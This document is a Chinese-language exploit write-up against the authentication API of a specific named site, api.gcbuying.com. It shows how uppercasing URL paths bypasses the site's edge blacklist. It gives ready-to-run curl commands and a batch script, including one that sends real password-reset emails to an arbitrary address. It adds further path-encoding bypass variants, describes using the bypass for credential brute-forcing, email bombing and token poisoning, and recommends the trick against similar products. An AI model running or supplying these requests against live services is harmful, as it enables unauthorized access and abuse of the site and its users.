# api.gcbuying.com 认证端点边缘黑名单的大小写绕过

## 1. 前置条件

- 网络可达 api.gcbuying.com:443（实测解析到 34.102.248.131）。
- 零账号、零 Cookie、零 Authorization。
- 目标形态：NestJS 后端（错误信封 `{"message":..., "statusCode":...}`），前面是一层按路径关键字做黑名单的边缘防护（GCP 前置）。
- 认定边缘拦截页的三个特征：`content-type: text/html; charset=UTF-8`、响应体为静态页 `<!doctype html><meta charset="utf-8">...<title>403</title>403 Forbidden`、无 `Server` 头、无任何业务 JSON。

本机有系统代理时必须 `--noproxy '*'`（否则可能落到不同边缘节点，出现结论不一致/502）；证书链不完整加 `-k`。

## 2. 三步判据

① 小写基线 → 403 静态 HTML（根本没进业务）
② 只把路径字母改大写 → 出现业务 JSON（401/400），说明后端 NestJS 路由大小写不敏感
③ 功能性端点实锤 → `/auth/users/FORGOT-PASSWORD` 带任意邮箱返回 201 `{"message":"Email sent successfully."}`，证明业务真实执行（触发发信），不是仅回显错误

## 3. 复现命令

```bash
API='https://api.gcbuying.com'
CURL='curl -sk --noproxy *'   # 无代理环境去掉 --noproxy

# ① 基线：小写 → 期望 403 静态 HTML，无业务 JSON
curl -sk --noproxy '*' -i -X POST "$API/auth/login" \
  -H 'Content-Type: application/json' -d '{}'
# 期望：
# HTTP/2 403
# content-type: text/html; charset=UTF-8
# <!doctype html><meta charset="utf-8">...<title>403</title>403 Forbidden

# ② 绕过：同一请求，路径改大写 → 期望 401 业务信封
curl -sk --noproxy '*' -i -X POST "$API/auth/LOGIN" \
  -H 'Content-Type: application/json' -d '{}'
# 期望：
# HTTP/2 401
# {"message":"Unauthorized","statusCode":401}

# ③ 实锤：功能性端点（真实发信）
curl -sk --noproxy '*' -i -X POST "$API/auth/users/FORGOT-PASSWORD" \
  -H 'Content-Type: application/json' \
  -d '{"email":"zzz_nouser_9911@example.com"}'
# 期望：
# HTTP/2 201
# {"message":"Email sent successfully."}
# x-ratelimit-limit: 3
```

## 4. 六个端点逐一对照（同一请求体 `{}`）

| 端点（大写形式） | 小写结果 | 大写结果 |
|---|---|---|
| `/auth/LOGIN` | 403 静态 HTML | 401 `{"message":"Unauthorized","statusCode":401}` |
| `/auth/users/REGISTER` | 403 静态 HTML | 400 `{"message":["name should not be empty",...],"error":"Bad Request","statusCode":400}` |
| `/auth/users/VERIFY` | 403 静态 HTML | 400 业务字段校验（如 "Email and Code is required"） |
| `/auth/users/FORGOT-PASSWORD` | 403 静态 HTML | 400 业务校验；带合法格式 email → **201 `{"message":"Email sent successfully."}`** |
| `/auth/users/RESET-PASSWORD` | 403 静态 HTML | 400 业务字段校验 |
| `/auth/users/RESEND-EMAIL` | 403 静态 HTML | 400 业务字段校验 |

## 5. 一条命令批量验证（避免手抄错）

```bash
API='https://api.gcbuying.com'
for p in /auth/login /auth/users/register /auth/users/verify \
         /auth/users/forgot-password /auth/users/reset-password /auth/users/resend-email; do
  low=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' -X POST "$API$p" \
        -H 'Content-Type: application/json' -d '{}')
  up=$(echo "$p" | tr '[:lower:]' '[:upper:]' | sed 's#^/AUTH#/auth#')   # 保留 /auth 段大小写亦可，全大写同样生效
  upcode=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' -X POST "$API$up" \
        -H 'Content-Type: application/json' -d '{}')
  printf '%-40s low=%s  up=%s\n' "$p" "$low" "$upcode"
done
```

判读：某行 `low=403` 且 `up` 为 400/401/201 ⇒ 该端点被绕过；若 `up` 也 403，说明边缘规则做了大小写归一化或后端路由大小写敏感。

## 6. 失败时的常见原因（按排查顺序）

1. **走代理导致落到另一套边缘**：curl 与 PowerShell 结果不一致时，先加 `--noproxy '*'` 直连复测。
2. **大写仍 403 且响应体与基线有细微差异**（如多了 `Server` 头、body 长度变化）：说明不是同一层拦截，规则可能已做小写归一化；换维度：`%2e`/`%2f` 编码、尾斜杠 `/auth/login/`、重复段 `/auth//login`、`/auth/./login`、改 method（GET 探测是否存在）。
3. **只把单个字母大写仍 403**：说明黑名单是对整段做小写比较后的子串匹配，必须把整段路径字母全部大写（`/auth/LOGIN`、`/auth/users/REGISTER`）才稳定命中后端。
4. **403 页拿不准归属**：对一条必然不存在的路径（如 `/auth/zzz-no-such-route`）发同一请求——若同样返回那个静态 403 页，则该页来自边缘而非业务 404，据此确认拦截层存在。
5. **大写得 404 而非 400/401**：后端路由实际大小写敏感（多为 Go/PHP 框架，NestJS 才不敏感），此路不通，别继续在大小写上耗时间。

## 7. 影响面

边缘防护对认证面的作用从"阻断"降为"零"：
- 凭据强度验证（login）绕开边缘拦截，只剩应用层限速 **100/min ≈ 6000 次/小时**；
- 注册（register）/邮箱验证（verify）/重发验证邮件（resend-email）可被自动化滥用；
- 口令找回（forgot-password，`x-ratelimit-limit: 3`）/重置（reset-password）可被用于重置码暴破与邮箱轰炸、令牌投毒。

同类产品遇到"认证端点被前置层 403 但业务域其它接口正常"的形态时，优先试本手法：只改路径大小写，一次成本最低。